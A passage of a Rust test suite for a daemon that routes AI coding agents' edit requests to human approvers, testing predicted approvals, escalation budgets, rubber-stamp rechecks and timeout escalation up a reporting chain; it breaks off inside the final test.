/// inside `docs/guide/`, at most `per_day` a day.
fn predicting_project(name: &str, per_day: u32, strict: bool) -> PathBuf {
    let dir = std::env::temp_dir().join(format!("mohar-daemon-{name}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    let mut init = Command::new(BIN);
    init.arg("--dir").arg(&dir).arg("init");
    if strict {
        init.arg("--strict-privacy");
    }
    assert!(init.status().expect("init").success());
    let mut policy = people_policy();
    policy["capabilities"]["fs.edit.docs"]["risk"] = json!("low");
    policy["people"]["members"]["user:dev-1"]["predict"] =
        json!({"fs.edit.docs": {"paths": ["docs/guide/**"], "per_day": per_day}});
    std::fs::write(dir.join("policy.json"), policy.to_string()).expect("policy");
    dir
}

const WRITER: &str = "agent:claude-code/docs-writer";

/// Arguments no other action in a test shares, so every ask is a new action.
fn args_n(n: u64) -> String {
    format!("{n:064x}")
}

/// Ask for `target` and have the dev answer the escalation; `yes` approves, otherwise refuses.
fn dev_answers(port: u16, target: &str, n: u64, yes: bool) {
    let a = ask_as(port, WRITER, "Edit", target, &args_n(n));
    assert_eq!(a["result"], "escalate", "{a}");
    assert_eq!(a["approver"]["to"], json!(["user:dev-1"]), "{a}");
    let body = json!({"receipt_seq": a["receipt_seq"], "by": "user:dev-1",
        "action_sha256": a["approver"]["action_sha256"]});
    let act = if yes { "/v1/approve" } else { "/v1/refuse" };
    let (status, r) = post(port, act, &body.to_string());
    assert_eq!(status, 200, "{r}");
}

/// The dev says yes on guide pages until the model answers for them once. Thirty answers is the
/// fewest a model is trained on, and it takes about fifty before one is sure enough.
fn teach_yes(port: u16) {
    teach_yes_as(port, WRITER, "user:dev-1");
}

fn teach_yes_as(port: u16, agent: &str, person: &str) {
    for n in 0..80 {
        let a = ask_as(
            port,
            agent,
            "Edit",
            &format!("docs/guide/t{n}.md"),
            &args_n(n),
        );
        if a["result"] == "allow" {
            assert!(n >= 30, "answered after {n} answers: {a}");
            return;
        }
        let body = json!({"receipt_seq": a["receipt_seq"], "by": person,
            "action_sha256": a["approver"]["action_sha256"]});
        assert_eq!(post(port, "/v1/approve", &body.to_string()).0, 200);
    }
    panic!("eighty yes answers and the model never answered");
}

fn predictions(port: u16) -> Value {
    let (status, p) = post(port, "/v1/predictions", "{}");
    assert_eq!(status, 200, "{p}");
    p
}

#[test]
fn a_confident_model_answers_yes_for_the_person_inside_their_limits_and_says_so() {
    let dir = predicting_project("predict-yes", 50, false);
    let d = Daemon::start(&dir, &[]);
    teach_yes(d.port);
    // One in twenty still goes to the dev as a check, so ask until the model answers.
    let mut yes = None;
    for n in 100..120 {
        let a = ask_as(
            d.port,
            WRITER,
            "Edit",
            &format!("docs/guide/n{n}.md"),
            &args_n(n),
        );
        if a["result"] == "allow" {
            yes = Some(a);
            break;
        }
        assert_eq!(
            a["approver"]["to"],
            json!(["user:dev-1"]),
            "a check goes to the dev"
        );
    }
    let yes = yes.expect("the model answered within twenty asks");
    assert_eq!(yes["predicted"]["by"], "user:dev-1", "{yes}");
    assert!(
        yes["predicted"]["p_yes"].as_f64().expect("p_yes") >= 0.98,
        "{yes}"
    );
    assert_eq!(yes["approver"], Value::Null, "nobody is asked");
    let seq = yes["receipt_seq"].as_u64().expect("seq");
    let receipt = &log_of(&dir)[seq as usize];
    assert_eq!(
        receipt["decision"],
        json!({"result": "allow", "level": 0, "by": "predicted", "to": ["user:dev-1"]})
    );
    // A predicted yes is not an escalation, so nobody answers it afterwards.
    let body = json!({"receipt_seq": seq, "by": "user:dev-1", "action_sha256": SHA});
    assert_eq!(post(d.port, "/v1/approve", &body.to_string()).0, 404);

    // Outside the dev's paths, on a capability they didn't switch on, or for an agent routed to
    // someone else, the person is asked.
    for (agent, target) in [
        (WRITER, "docs/other.md"),
        (WRITER, "src/a.rs"),
        ("agent:other/1", "docs/guide/x.md"),
    ] {
        let a = ask_as(d.port, agent, "Edit", target, &args_n(500));
        assert_eq!(a["result"], "escalate", "{agent} {target}");
        assert_eq!(a["predicted"], Value::Null, "{agent} {target}");
    }
    d.stop();
    verify(&dir);
}

#[test]
fn too_few_answers_or_a_mixed_record_and_the_person_is_asked() {
    let dir = predicting_project("predict-few", 50, false);
    let d = Daemon::start(&dir, &[]);
    for n in 0..29 {
        dev_answers(d.port, &format!("docs/guide/t{n}.md"), n, true);
    }
    let a = ask_as(d.port, WRITER, "Edit", "docs/guide/x.md", &args_n(99));
    assert_eq!(
        a["result"], "escalate",
        "29 answers are too few for a model"
    );
    d.stop();

    let dir = predicting_project("predict-mixed", 50, false);
    let d = Daemon::start(&dir, &[]);
    for n in 0..40 {
        dev_answers(d.port, &format!("docs/guide/t{n}.md"), n, n % 2 == 0);
    }
    for n in 100..110 {
        let a = ask_as(
            d.port,
            WRITER,
            "Edit",
            &format!("docs/guide/n{n}.md"),
            &args_n(n),
        );
        assert_eq!(
            a["result"], "escalate",
            "half yes is nowhere near sure: {a}"
        );
    }
    assert_eq!(
        predictions(d.port)["people"]["user:dev-1"]["predicted_today"],
        0
    );
}

#[test]
fn the_daily_count_holds_across_a_restart() {
    let dir = predicting_project("predict-daily", 2, false);
    let d = Daemon::start(&dir, &[]);
    teach_yes(d.port);
    let mut n = 100;
    let mut allowed = 1;
    while allowed < 2 && n < 140 {
        let a = ask_as(
            d.port,
            WRITER,
            "Edit",
            &format!("docs/guide/n{n}.md"),
            &args_n(n),
        );
        allowed += usize::from(a["result"] == "allow");
        n += 1;
    }
    assert_eq!(allowed, 2);
    let a = ask_as(d.port, WRITER, "Edit", "docs/guide/over.md", &args_n(n));
    assert_eq!(a["result"], "escalate", "the third today goes to the dev");
    assert_eq!(
        predictions(d.port)["people"]["user:dev-1"]["predicted_today"],
        2
    );
    d.stop();
    let d = Daemon::start(&dir, &[]);
    assert_eq!(
        predictions(d.port)["people"]["user:dev-1"]["predicted_today"],
        2
    );
    let a = ask_as(
        d.port,
        WRITER,
        "Edit",
        "docs/guide/over2.md",
        &args_n(n + 1),
    );
    assert_eq!(a["result"], "escalate", "a restart doesn't reset the count");
}

#[test]
fn checks_go_to_the_person_and_their_answers_measure_agreement_across_a_restart() {
    let dir = predicting_project("predict-checks", 1000, false);
    let d = Daemon::start(&dir, &[]);
    teach_yes(d.port);
    // Teaching can already have answered a check (the model was sure, the draw sent it to the dev
    // anyway), so count from here.
    let before = predictions(d.port)["people"]["user:dev-1"].clone();
    let count = |k: &str| before[k].as_u64().unwrap_or(0);
    let mut checks = Vec::new();
    let mut allowed = 1;
    let mut n = 100;
    while checks.len() < 2 && n < 600 {
        let a = ask_as(
            d.port,
            WRITER,
            "Edit",
            &format!("docs/guide/n{n}.md"),
            &args_n(n),
        );
        if a["result"] == "allow" {
            allowed += 1;
        } else {
            checks.push(a);
        }
        n += 1;
    }
    assert_eq!(checks.len(), 2, "one in twenty is a check");
    for (a, act) in checks.iter().zip(["/v1/approve", "/v1/refuse"]) {
        assert_eq!(
            a["predicted"],
            Value::Null,
            "the person isn't told it's a check"
        );
        let body = json!({"receipt_seq": a["receipt_seq"], "by": "user:dev-1",
            "action_sha256": a["approver"]["action_sha256"]});
        assert_eq!(post(d.port, act, &body.to_string()).0, 200);
    }
    let want = json!({"predicted_today": allowed, "checks": count("checks") + 2,
        "agreed": count("agreed") + 1});
    assert_eq!(predictions(d.port)["people"]["user:dev-1"], want);
    d.stop();
    let d = Daemon::start(&dir, &[]);
    assert_eq!(
        predictions(d.port)["people"]["user:dev-1"],
        want,
        "rebuilt from the log"
    );
    d.stop();
    verify(&dir);
}

#[test]
fn in_strict_privacy_mode_nothing_is_predicted() {
    let dir = predicting_project("predict-strict", 50, true);
    let d = Daemon::start(&dir, &[]);
    for n in 0..60 {
        dev_answers(d.port, &format!("docs/guide/t{n}.md"), n, true);
    }
    for n in 100..110 {
        let a = ask_as(
            d.port,
            WRITER,
            "Edit",
            &format!("docs/guide/n{n}.md"),
            &args_n(n),
        );
        assert_eq!(a["result"], "escalate", "{a}");
    }
    assert_eq!(predictions(d.port)["people"], json!({}));
    for wrong in ["", "[]", r#"{"by": "user:dev-1"}"#] {
        assert_eq!(post(d.port, "/v1/predictions", wrong).0, 400, "{wrong:?}");
    }
}

#[test]
fn an_escalation_that_goes_to_several_people_is_never_predicted() {
    let dir = predicting_project("predict-owners", 50, false);
    let mut policy: Value =
        serde_json::from_str(&std::fs::read_to_string(dir.join("policy.json")).expect("policy"))
            .expect("json");
    // The first owner says yes to everything and let their answers be predicted, but anything no
    // delegator holds goes to both owners, and either may answer.
    policy["people"]["owners"] = json!(["user:dev-1", "user:owner-2"]);
    std::fs::write(dir.join("policy.json"), policy.to_string()).expect("policy");
    let d = Daemon::start(&dir, &[]);
    for n in 0..70 {
        let a = ask_as(
            d.port,
            "agent:other/1",
            "Edit",
            &format!("docs/guide/t{n}.md"),
            &args_n(n),
        );
        assert_eq!(a["result"], "escalate", "after {n} yes answers: {a}");
        assert_eq!(a["approver"]["to"], json!(["user:dev-1", "user:owner-2"]));
        let body = json!({"receipt_seq": a["receipt_seq"], "by": "user:dev-1",
            "action_sha256": a["approver"]["action_sha256"]});
        assert_eq!(post(d.port, "/v1/approve", &body.to_string()).0, 200);
    }
}

/// A project with `policy`, in strict privacy mode if asked.
fn project_with(name: &str, policy: &Value, strict: bool) -> PathBuf {
    let dir = std::env::temp_dir().join(format!("mohar-daemon-{name}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    let mut init = Command::new(BIN);
    init.arg("--dir").arg(&dir).arg("init");
    if strict {
        init.arg("--strict-privacy");
    }
    assert!(init.status().expect("init").success());
    std::fs::write(dir.join("policy.json"), policy.to_string()).expect("policy");
    dir
}

/// The routed team with the dev asked at most `per_hour` escalations an hour.
fn budget_policy(per_hour: u32) -> Value {
    let mut policy = people_policy();
    policy["people"]["members"]["user:dev-1"]["escalations_per_hour"] = json!(per_hour);
    policy
}

fn load(port: u16) -> Value {
    let (status, l) = post(port, "/v1/load", "{}");
    assert_eq!(status, 200, "{l}");
    l
}

/// Ask for a docs page nobody asked about yet.
fn ask_page(port: u16, n: u64) -> Value {
    ask_as(port, WRITER, "Edit", &format!("docs/p{n}.md"), &args_n(n))
}

#[test]
fn past_their_budget_a_person_is_not_asked_and_the_hold_survives_a_restart() {
    let dir = project_with("budget", &budget_policy(2), false);
    let d = Daemon::start(&dir, &[]);
    let first = ask_page(d.port, 0);
    assert_eq!(first["result"], "escalate", "{first}");
    assert_eq!(ask_page(d.port, 1)["result"], "escalate");
    // Asking again about the same action costs nothing and isn't held, even with the budget full.
    let again = ask_page(d.port, 0);
    assert_eq!(again["approver"]["to"], json!(["user:dev-1"]), "{again}");

    let held = ask_page(d.port, 2);
    assert_eq!(held["result"], "deny", "{held}");
    assert_eq!(held["held"]["to"], json!(["user:dev-1"]), "{held}");
    let wait = held["held"]["retry_after"].as_u64().expect("retry_after");
    assert!((3_500..=3_600).contains(&wait), "{held}");
    assert_eq!(held["approver"], Value::Null, "nobody is asked: {held}");
    assert_eq!(held["gate"], Value::Null, "no gate stopped it: {held}");
    let seq = held["receipt_seq"].as_u64().expect("seq");
    assert_eq!(
        log_of(&dir)[seq as usize]["decision"],
        json!({"result": "deny", "level": 0, "by": "budget", "to": ["user:dev-1"]})
    );
    // A hold is no question, so there is nothing to answer.
    let body = json!({"receipt_seq": seq, "by": "user:dev-1", "action_sha256": SHA});
    assert_eq!(post(d.port, "/v1/approve", &body.to_string()).0, 404);
    assert_eq!(
        post(
            d.port,
            "/v1/escalation",
            &json!({"receipt_seq": seq}).to_string()
        )
        .0,
        404
    );

    let want = json!({"people": {"user:dev-1": {
        "per_hour": 2, "set": 2, "flagged": false, "asked": 2, "held": 1,
        "agents": {WRITER: 1}, "flooding": []}}});
    assert_eq!(load(d.port), want, "people with no budget aren't listed");
    for wrong in ["", "[]", r#"{"by": "user:dev-1"}"#] {
        assert_eq!(post(d.port, "/v1/load", wrong).0, 400, "{wrong:?}");
    }
    d.stop();

    let d = Daemon::start(&dir, &[]);
    assert_eq!(load(d.port), want, "rebuilt from the log");
    let still = ask_page(d.port, 3);
    assert_eq!(
        still["result"], "deny",
        "a restart doesn't refill it: {still}"
    );
    assert_eq!(
        ask_page(d.port, 0)["result"],
        "escalate",
        "still costs nothing"
    );

    // Answering and using an approval doesn't take a place either.
    let body = json!({"receipt_seq": first["receipt_seq"], "by": "user:dev-1",
        "action_sha256": first["approver"]["action_sha256"]});
    assert_eq!(post(d.port, "/v1/approve", &body.to_string()).0, 200);
    assert_eq!(ask_page(d.port, 0)["result"], "allow", "the approval runs");
    assert_eq!(load(d.port)["people"]["user:dev-1"]["asked"], 2);

    // Someone else's agent goes to someone else.
    let other = ask_as(d.port, "agent:other/1", "Edit", "src/a.rs", &args_n(9));
    assert_eq!(other["result"], "escalate", "{other}");
    d.stop();
    verify(&dir);
}

#[test]
fn a_budget_of_one_person_never_touches_another_s() {
    let dir = project_with("budget-own", &budget_policy(1), false);
    let d = Daemon::start(&dir, &[]);
    assert_eq!(ask_page(d.port, 0)["result"], "escalate");
    assert_eq!(ask_page(d.port, 1)["result"], "deny");
    // Code edits go up to the lead, who has no budget.
    for n in 0..5 {
        let a = ask_as(
            d.port,
            WRITER,
            "Edit",
            &format!("src/{n}.rs"),
            &args_n(100 + n),
        );
        assert_eq!(a["approver"]["to"], json!(["user:lead-1"]), "{a}");
    }
}

#[test]
fn several_people_are_asked_only_if_they_have_room_and_held_when_all_are_full() {
    let mut policy = people_policy();
    policy["people"]["owners"] = json!(["user:owner-1", "user:owner-2"]);
    policy["people"]["members"]["user:owner-1"] = json!({"escalations_per_hour": 1});
    policy["people"]["members"]["user:owner-2"] = json!({"escalations_per_hour": 2});
    let dir = project_with("budget-owners", &policy, false);
    let d = Daemon::start(&dir, &[]);
    let ask = |n: u64| {
        ask_as(
            d.port,
            "agent:other/1",
            "Bash",
            &format!("migrate {n}"),
            &args_n(n),
        )
    };
    let both = ["user:owner-1", "user:owner-2"];
    assert_eq!(ask(0)["approver"]["to"], json!(both));
    let one = ask(1);
    assert_eq!(one["approver"]["to"], json!(["user:owner-2"]), "{one}");
    let seq = one["receipt_seq"].as_u64().expect("seq");
    assert_eq!(
        log_of(&dir)[seq as usize]["decision"]["to"],
        json!(["user:owner-2"])
    );
    // Only someone it went to may answer it.
    let body = json!({"receipt_seq": seq, "by": "user:owner-1",
        "action_sha256": one["approver"]["action_sha256"]});
    assert_eq!(post(d.port, "/v1/approve", &body.to_string()).0, 403);
    let held = ask(2);
    assert_eq!(held["held"]["to"], json!(both), "{held}");
    let people = &load(d.port)["people"];
    assert_eq!(people["user:owner-1"]["asked"], 1, "{people}");
    assert_eq!(people["user:owner-2"]["asked"], 2, "{people}");
    assert_eq!(people["user:owner-1"]["held"], 1, "{people}");
}

#[test]
fn a_two_person_capability_is_held_when_fewer_than_two_have_room() {
    let mut policy = people_policy();
    policy["gates"] = json!({"two_person": ["fs.edit.code"]});
    policy["people"]["members"]["user:lead-1"]["escalations_per_hour"] = json!(1);
    let dir = project_with("budget-two", &policy, false);
    let d = Daemon::start(&dir, &[]);
    let ask = |n: u64| ask_as(d.port, WRITER, "Edit", &format!("src/{n}.rs"), &args_n(n));
    assert_eq!(
        ask(0)["approver"]["to"],
        json!(["user:lead-1", "user:owner-1"])
    );
    let held = ask(1);
    assert_eq!(
        held["result"], "deny",
        "one person left can't give two approvals: {held}"
    );
    assert_eq!(
        held["held"]["to"],
        json!(["user:lead-1"]),
        "only the full one is named"
    );
}

#[test]
fn a_two_person_route_with_one_person_is_not_a_hold() {
    // Nobody's budget is full, so this is the ordinary escalation it always was.
    let mut policy = people_policy();
    policy["gates"] = json!({"two_person": ["fs.edit.docs"]});
    policy["people"] = json!({"owners": ["user:owner-1"],
        "members": {"user:owner-1": {"holds": ["*"], "escalations_per_hour": 5}},
        "delegations": [{"agent": "agent:claude-code/docs-*", "from": "user:owner-1"}]});
    let dir = project_with("budget-one-route", &policy, false);
    let d = Daemon::start(&dir, &[]);
    let a = ask_page(d.port, 0);
    assert_eq!(a["result"], "escalate", "{a}");
    assert_eq!(a["held"], Value::Null, "{a}");
}

#[test]
fn a_predicted_answer_uses_no_budget() {
    let mut policy = people_policy();
    policy["capabilities"]["fs.edit.docs"]["risk"] = json!("low");
    policy["people"]["members"]["user:dev-1"]["predict"] =
        json!({"fs.edit.docs": {"paths": ["docs/guide/**"], "per_day": 1000}});
    policy["people"]["members"]["user:dev-1"]["escalations_per_hour"] = json!(1000);
    let dir = project_with("budget-predicted", &policy, false);
    let d = Daemon::start(&dir, &[]);
    teach_yes(d.port);
    let before = load(d.port)["people"]["user:dev-1"]["asked"]
        .as_u64()
        .expect("asked");
    let (mut allowed, mut asked) = (0, 0);
    for n in 100..130 {
        let a = ask_as(
            d.port,
            WRITER,
            "Edit",
            &format!("docs/guide/n{n}.md"),
            &args_n(n),
        );
        if a["result"] == "allow" {
            allowed += 1;
        } else {
            asked += 1;
        }
    }
    assert!(allowed > 0);
    assert_eq!(
        load(d.port)["people"]["user:dev-1"]["asked"],
        before + asked
    );
    // With the budget full, a model's yes still answers: it asks nobody, so nothing is held for it.
    drop(d);
    policy["people"]["members"]["user:dev-1"]["escalations_per_hour"] = json!(1);
    std::fs::write(dir.join("policy.json"), policy.to_string()).expect("policy");
    let d = Daemon::start(&dir, &[]);
    let mut predicted = 0;
    for n in 200..230 {
        let a = ask_as(
            d.port,
            WRITER,
            "Edit",
            &format!("docs/guide/n{n}.md"),
            &args_n(n),
        );
        if a["predicted"]["by"] == "user:dev-1" {
            predicted += 1;
            assert!(a["held"].is_null(), "{a}");
        }
    }
    assert!(predicted > 0, "the full budget stopped predicted answers");
}

#[test]
fn in_strict_privacy_mode_budgets_hold_and_the_receipt_names_a_pseudonym() {
    let dir = project_with("budget-strict", &budget_policy(1), true);
    let d = Daemon::start(&dir, &[]);
    assert_eq!(ask_page(d.port, 0)["result"], "escalate");
    assert_eq!(
        ask_page(d.port, 0)["result"],
        "escalate",
        "same action, free"
    );
    let held = ask_page(d.port, 1);
    assert_eq!(
        held["held"]["to"],
        json!(["user:dev-1"]),
        "answers name people: {held}"
    );
    let seq = held["receipt_seq"].as_u64().expect("seq");
    let to = log_of(&dir)[seq as usize]["decision"]["to"][0].clone();
    assert!(to.as_str().expect("to").starts_with("hmac-sha256:"), "{to}");
    let people = &load(d.port)["people"];
    assert_eq!(people["user:dev-1"]["asked"], 1, "{people}");
    assert_eq!(people["user:dev-1"]["held"], 1, "{people}");
    d.stop();
    let d = Daemon::start(&dir, &[]);
    assert_eq!(
        ask_page(d.port, 2)["result"],
        "deny",
        "a restart doesn't refill it"
    );
    assert_eq!(load(d.port)["people"]["user:dev-1"]["held"], 2);
    d.stop();
    verify(&dir);
}

#[test]
fn a_hold_is_not_a_near_miss() {
    use mohar_core::trust::{review_per_mille, sampled_at};
    let mut policy = budget_policy(1);
    policy["capabilities"]["fs.edit.docs"]["risk"] = json!("low");
    let dir = project_with("budget-near-miss", &policy, false);
    let d = Daemon::start(&dir, &[]);
    assert_eq!(ask_page(d.port, 0)["result"], "escalate");
    assert_eq!(ask_page(d.port, 1)["held"]["to"], json!(["user:dev-1"]));
    d.stop();
    earn_docs_trust(&dir, WRITER);
    let seed = mohar_core::store::FileLog::open(&dir)
        .expect("open")
        .review_seed();
    let d = Daemon::start(&dir, &[]);
    for _ in 0..40 {
        let a = ask_as(d.port, WRITER, "Edit", "docs/a.md", SHA);
        assert_eq!(a["result"], "allow", "{a}");
        let seq = a["receipt_seq"].as_u64().expect("seq");
        assert_eq!(
            a["review"].as_bool(),
            Some(sampled_at(&seed, seq, review_per_mille(1))),
            "no raised sampling after a hold (receipt {seq})"
        );
    }
}

#[test]
fn a_reviewer_flagged_for_rubber_stamping_gets_half_their_budget() {
    let dir = project_with("budget-flagged", &budget_policy(3), false);
    let d = Daemon::start(&dir, &[]);
    // Fifty quick-enough accepts in a row by dev-1, on code edits that go to the owner, so none of
    // them uses dev-1's budget.
    for n in 0..50 {
        let a = ask_as(
            d.port,
            "agent:test/1",
            "Edit",
            &format!("src/f{n}.rs"),
            &args_n(n),
        );
        assert_eq!(a["approver"]["to"], json!(["user:owner-1"]), "{a}");
        let o = json!({"receipt_seq": a["receipt_seq"], "verifier": "human", "result": "pass",
            "evidence_sha256": SHA, "reviewer": "user:dev-1", "review_secs": 60});
        assert_eq!(post(d.port, "/v1/outcome", &o.to_string()).0, 200);
    }
    let me = |port| load(port)["people"]["user:dev-1"].clone();
    let want = json!({"per_hour": 2, "set": 3, "flagged": true, "asked": 0, "held": 0,
        "agents": {}, "flooding": []});
    assert_eq!(me(d.port), want);
    assert_eq!(ask_page(d.port, 0)["result"], "escalate");
    assert_eq!(ask_page(d.port, 1)["result"], "escalate");
    let held = ask_page(d.port, 2);
    assert_eq!(
        held["held"]["to"],
        json!(["user:dev-1"]),
        "two of three: {held}"
    );
    d.stop();
    // A restart rebuilds the flag from the human outcomes, so the cut stays.
    let d = Daemon::start(&dir, &[]);
    assert_eq!(me(d.port)["per_hour"], 2);
    assert_eq!(me(d.port)["flagged"], true);
}

#[test]
fn an_agent_asking_far_more_than_usual_is_named_in_the_load_report() {
    let dir = project_with("budget-flood", &budget_policy(100), false);
    let d = Daemon::start(&dir, &[]);
    for n in 0..4 {
        ask_page(d.port, n);
    }
    assert_eq!(load(d.port)["people"]["user:dev-1"]["flooding"], json!([]));
    ask_page(d.port, 4);
    assert_eq!(
        load(d.port)["people"]["user:dev-1"]["flooding"],
        json!([WRITER])
    );
    d.stop();
    let d = Daemon::start(&dir, &[]);
    assert_eq!(
        load(d.port)["people"]["user:dev-1"]["flooding"],
        json!([WRITER]),
        "rebuilt from the log"
    );
}

/// One accept by `reviewer` on a code edit that goes to the owner: the outcome's answer.
fn accept(port: u16, n: u64, reviewer: &str) -> Value {
    let a = ask_as(
        port,
        "agent:test/1",
        "Edit",
        &format!("src/f{n}.rs"),
        &args_n(n),
    );
    let o = json!({"receipt_seq": a["receipt_seq"], "verifier": "human", "result": "pass",
        "evidence_sha256": SHA, "reviewer": reviewer, "review_secs": 60});
    let (status, answer) = post(port, "/v1/outcome", &o.to_string());
    assert_eq!(status, 200, "{answer}");
    answer
}

fn open_rechecks(port: u16) -> Vec<u64> {
    let (status, r) = post(port, "/v1/rechecks", "{}");
    assert_eq!(status, 200, "{r}");
    r["open"]
        .as_array()
        .expect("open")
        .iter()
        .map(|o| o["receipt_seq"].as_u64().expect("seq"))
        .collect()
}

fn recheck(port: u16, seq: u64, by: &str, result: &str) -> (u16, Value) {
    let b = json!({"receipt_seq": seq, "verifier": "recheck", "result": result,
        "evidence_sha256": SHA, "reviewer": by, "review_secs": 90});
    post(port, "/v1/outcome", &b.to_string())
}

#[test]
fn accepts_drawn_for_a_recheck_are_listed_and_survive_a_restart() {
    let dir = project_with("rechecks-drawn", &budget_policy(3), false);
    let d = Daemon::start(&dir, &[]);
    let mut drawn = Vec::new();
    for n in 0..40 {
        let a = accept(d.port, n, "user:dev-1");
        if a["recheck"] == true {
            drawn.push(a["receipt_seq"].as_u64().expect("seq"));
        }
    }
    assert_eq!(open_rechecks(d.port), drawn);
    let (status, r) = post(d.port, "/v1/rechecks", "{}");
    assert_eq!(status, 200);
    for o in r["open"].as_array().expect("open") {
        assert_eq!(o["reviewer"], "user:dev-1", "{o}");
    }
    assert_eq!(post(d.port, "/v1/rechecks", "[]").0, 400);
    d.stop();
    let d = Daemon::start(&dir, &[]);
    assert_eq!(open_rechecks(d.port), drawn, "rebuilt from the log");
}

#[test]
fn a_recheck_by_someone_else_clears_a_flag_and_a_restart_keeps_it_cleared() {
    let dir = project_with("rechecks-clear", &budget_policy(3), false);
    let d = Daemon::start(&dir, &[]);
    let flagged = |port| load(port)["people"]["user:dev-1"]["flagged"].clone();
    let mut last = Value::Null;
    for n in 0..50 {
        last = accept(d.port, n, "user:dev-1");
    }
    assert_eq!(flagged(d.port), true);
    assert_eq!(
        last["recheck"], true,
        "a flagged reviewer's accept is always drawn"
    );
    let seq = last["receipt_seq"].as_u64().expect("seq");

    // Wrong ways in.
    assert_eq!(
        recheck(d.port, seq, "user:dev-1", "pass").0,
        403,
        "their own accept"
    );
    assert_eq!(recheck(d.port, seq, "user:lead-1", "unknown").0, 400);
    assert_eq!(
        recheck(d.port, seq - 1, "user:lead-1", "pass").0,
        404,
        "not an open re-check"
    );
    let no_reviewer = json!({"receipt_seq": seq, "verifier": "recheck", "result": "pass",
        "evidence_sha256": SHA});
    assert_eq!(post(d.port, "/v1/outcome", &no_reviewer.to_string()).0, 400);
    let by_call = json!({"call_id": "x", "verifier": "recheck", "result": "pass",
        "evidence_sha256": SHA, "reviewer": "user:lead-1", "review_secs": 9});
    assert_eq!(post(d.port, "/v1/outcome", &by_call.to_string()).0, 400);

    // A failed re-check keeps the flag, closes that one, and says nothing about the agent.
    let (status, failed) = recheck(d.port, seq, "user:lead-1", "fail");
    assert_eq!(status, 200, "{failed}");
    assert_eq!(flagged(d.port), true);
    assert_eq!(
        recheck(d.port, seq, "user:lead-1", "pass").0,
        404,
        "closed once"
    );
    let r = &log_of(&dir)[failed["receipt_seq"].as_u64().expect("seq") as usize];
    assert_eq!(r["verification"]["kind"], "recheck");
    assert_eq!(r["verification"]["of"], seq);
    assert_eq!(r["verification"]["reviewer"], "user:lead-1");
    let next = ask_as(d.port, "agent:test/1", "Edit", "src/next.rs", &args_n(99));
    assert_eq!(
        next["lessons"],
        json!([]),
        "not a failure of the agent's: {next}"
    );

    // The next accept is drawn too, and a pass clears the flag.
    let again = accept(d.port, 50, "user:dev-1");
    assert_eq!(again["recheck"], true);
    let seq = again["receipt_seq"].as_u64().expect("seq");
    assert_eq!(recheck(d.port, seq, "user:lead-1", "pass").0, 200);
    assert_eq!(flagged(d.port), false);
    assert!(!open_rechecks(d.port).contains(&seq));
    d.stop();
    let d = Daemon::start(&dir, &[]);
    assert_eq!(flagged(d.port), false, "a restart keeps it cleared");
    assert_eq!(load(d.port)["people"]["user:dev-1"]["per_hour"], 3);
}

fn timeout_policy(secs: u64) -> Value {
    let mut policy = people_policy();
    policy["people"]["escalation_timeout_secs"] = json!(secs);
    policy
}

/// Longer than a one-second timeout, whichever way the receipts' timestamps round.
fn past_timeout() {
    std::thread::sleep(std::time::Duration::from_millis(1_100));
}

#[test]
fn an_unanswered_question_walks_up_the_chain_and_is_denied_at_the_end() {
    let dir = project_with("walk", &timeout_policy(1), false);
    let d = Daemon::start(&dir, &[]);
    let first = ask_page(d.port, 0);
    assert_eq!(first["approver"]["to"], json!(["user:dev-1"]), "{first}");

    past_timeout();
    let second = ask_page(d.port, 0);
    assert_eq!(second["result"], "escalate", "{second}");
    assert_eq!(second["approver"]["to"], json!(["user:lead-1"]), "{second}");
    assert_eq!(second["approver"]["via"], "reporting_tree", "{second}");
    // The receipt says who has it now.
    let seq = second["receipt_seq"].as_u64().expect("seq") as usize;
    assert_eq!(log_of(&dir)[seq]["decision"]["to"], json!(["user:lead-1"]));
    d.stop();

    // A restart keeps the position: the next level, not the first person again.
    let d = Daemon::start(&dir, &[]);
    past_timeout();
    let third = ask_page(d.port, 0);
    assert_eq!(third["approver"]["to"], json!(["user:owner-1"]), "{third}");
    assert_eq!(third["approver"]["via"], "owners", "{third}");

    past_timeout();
    let end = ask_page(d.port, 0);
    assert_eq!(end["result"], "deny", "{end}");
    assert_eq!(end["approver"], Value::Null, "nobody is asked: {end}");
    assert_eq!(end["gate"], Value::Null, "no gate stopped it: {end}");
    assert_eq!(end["timed_out"], json!(["user:owner-1"]), "{end}");
    let seq = end["receipt_seq"].as_u64().expect("seq") as usize;
    assert_eq!(
        log_of(&dir)[seq]["decision"],
        json!({"result": "deny", "level": 0, "by": "timeout"})
    );

    // It is closed for everyone asked, so a late yes can't let it through.
    for (asked, by) in [(&first, "user:dev-1"), (&third, "user:owner-1")] {
        let body = json!({"receipt_seq": asked["receipt_seq"], "by": by,
            "action_sha256": asked["approver"]["action_sha256"]});
        assert_eq!(
            post(d.port, "/v1/approve", &body.to_string()).0,
            404,
            "{by}"
        );
    }
    d.stop();

    // The ending survives a restart too, and asking again is a new question from the first level.
    let d = Daemon::start(&dir, &[]);
    let body = json!({"receipt_seq": first["receipt_seq"], "by": "user:dev-1",
        "action_sha256": first["approver"]["action_sha256"]});
    assert_eq!(post(d.port, "/v1/approve", &body.to_string()).0, 404);
    let again = ask_page(d.port, 0);
    assert_eq!(again["approver"]["to"], json!(["user:dev-1"]), "{again}");
    d.stop();
    verify(&dir);
}

#[test]
fn inside_the_timeout_a_question_stays_with_the_person_who_has_it() {
    let dir = project_with("walk-inside", &timeout_policy(3_600), false);
    let d = Daemon::start(&dir, &[]);
    ask_page(d.port, 0);
    let same = ask_page(d.port, 0);
    assert_eq!(same["approver"]["to"], json!(["user:dev-1"]), "{same}");
    d.stop();
}

#[test]
fn a_refused_question_starts_again_at_the_first_level() {
    let dir = project_with("walk-refused", &timeout_policy(1), false);
    let d = Daemon::start(&dir, &[]);
    ask_page(d.port, 0);
    past_timeout();
    let second = ask_page(d.port, 0);
    assert_eq!(second["approver"]["to"], json!(["user:lead-1"]), "{second}");
    let body = json!({"receipt_seq": second["receipt_seq"], "by": "user:lead-1",
        "action_sha256": second["approver"]["action_sha256"]});
    assert_eq!(post(d.port, "/v1/refuse", &body.to_string()).0, 200);
    // Long enough that a walk left open would have moved on.
    past_timeout();
    let fresh = ask_page(d.port, 0);
    assert_eq!(fresh["approver"]["to"], json!(["user:dev-1"]), "{fresh}");
    d.stop();
}

#[test]
fn in_strict_privacy_mode_a_question_still_walks() {
    let dir = project_with("walk-strict", &timeout_policy(1), true);
    let d = Daemon::start(&dir, &[]);
